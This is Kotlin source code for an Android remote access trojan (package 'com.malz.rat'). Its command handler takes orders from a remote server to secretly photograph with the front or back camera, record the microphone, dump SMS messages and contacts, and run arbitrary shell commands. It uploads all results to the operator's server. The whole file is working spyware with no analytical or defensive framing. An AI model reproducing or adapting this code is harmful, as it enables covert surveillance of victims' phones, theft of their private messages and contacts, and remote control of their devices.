package com.malz.rat

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.graphics.BitmapFactory
import android.media.MediaRecorder
import android.os.Build
import android.provider.ContactsContract
import android.provider.Telephony
import androidx.core.content.ContextCompat
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONArray
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.io.File
import kotlin.concurrent.thread

class CommandHandler(
    private val context: Context,
    private val deviceId: String,
    private val cmdId: Int,
    private val client: OkHttpClient
) {
    fun execute(cmd: String) {
        thread {
            when {
                cmd == "camera_front" -> takePhoto(true)
                cmd == "camera_back" -> takePhoto(false)
                cmd == "mic_10s" -> recordMic()
                cmd == "sms" -> readSms()
                cmd == "contacts" -> readContacts()
                else -> runShell(cmd)
            }
        }
    }

    private fun runShell(cmd: String) {
        try {
            val process = Runtime.getRuntime().exec(cmd)
            val output = process.inputStream.bufferedReader().readText()
            sendResult(output)
        } catch (e: Exception) { sendResult("Error: ${e.message}") }
    }

    private fun readSms() {
        if (ContextCompat.checkSelfPermission(context, Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED) {
            sendResult("Izin SMS ditolak"); return
        }
        val cursor = context.contentResolver.query(Telephony.Sms.CONTENT_URI, null, null, null, null)
        val list = JSONArray()
        cursor?.use {
            while (it.moveToNext()) {
                val obj = JSONObject()
                obj.put("address", it.getString(it.getColumnIndexOrThrow(Telephony.Sms.ADDRESS)))
                obj.put("body", it.getString(it.getColumnIndexOrThrow(Telephony.Sms.BODY)))
                list.put(obj)
            }
        }
        sendResult(list.toString(2))
    }

    private fun readContacts() {
        if (ContextCompat.checkSelfPermission(context, Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) {
            sendResult("Izin kontak ditolak"); return
        }
        val cursor = context.contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)
        val list = JSONArray()
        cursor?.use {
            while (it.moveToNext()) {
                val obj = JSONObject()
                obj.put("name", it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)))
                obj.put("phone", it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER)))
                list.put(obj)
            }
        }
        sendResult(list.toString(2))
    }

    private fun takePhoto(isFront: Boolean) {
        try {
            val cameraId = if (isFront) 1 else 0 
            val camera = android.hardware.Camera.open(cameraId)
            camera.startPreview()
            Thread.sleep(1000)
            camera.takePicture(null, null) { data, _ ->
                val bmp = BitmapFactory.decodeByteArray(data, 0, data.size)
                val bos = ByteArrayOutputStream()
                bmp.compress(android.graphics.Bitmap.CompressFormat.JPEG, 80, bos)
                camera.release()
                sendFile(bos.toByteArray(), "jpg")
            }
        } catch (e: Exception) { sendResult("Camera error: ${e.message}") }
    }

    private fun recordMic() {
        if (ContextCompat.checkSelfPermission(context, Manifest.permission.RECORD_AUDIO) != PackageManager.PERMISSION_GRANTED) {
            sendResult("Izin mic ditolak"); return
        }
        val file = File(context.cacheDir, "mic_$cmdId.3gp")
        val recorder = MediaRecorder()
        recorder.setAudioSource(MediaRecorder.AudioSource.MIC)
        recorder.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP)
        recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB)
        recorder.setOutputFile(file.absolutePath)
        try {
            recorder.prepare(); recorder.start()
            Thread.sleep(10000)
            recorder.stop(); recorder.release()
            sendFile(file.readBytes(), "3gp")
            file.delete()
        } catch (e: Exception) { sendResult("Mic error: ${e.message}") }
    }

    private fun sendFile(bytes: ByteArray, ext: String) {
        val body = MultipartBody.Builder().setType(MultipartBody.FORM)
            .addFormDataPart("command_id", cmdId.toString())
            .addFormDataPart("device_id", deviceId)
            .addFormDataPart("file", "file.$ext", bytes.toRequestBody("application/octet-stream".toMediaType()))
            .build()
        val req = Request.Builder().url(BuildConfig.SERVER_URL + "/api/device/result").post(body).build()
        try { client.newCall(req).execute().close() } catch (e: Exception) {}
    }

    private fun sendResult(output: String) {
        val json = JSONObject().apply {
            put("command_id", cmdId)
            put("device_id", deviceId)
            put("output", output)
        }
        val body = json.toString().toRequestBody("application/json".toMediaType())
        val req = Request.Builder().url(BuildConfig.SERVER_URL + "/api/device/result").post(body).build()
        try { client.newCall(req).execute().close() } catch (e: Exception) {}
    }
}
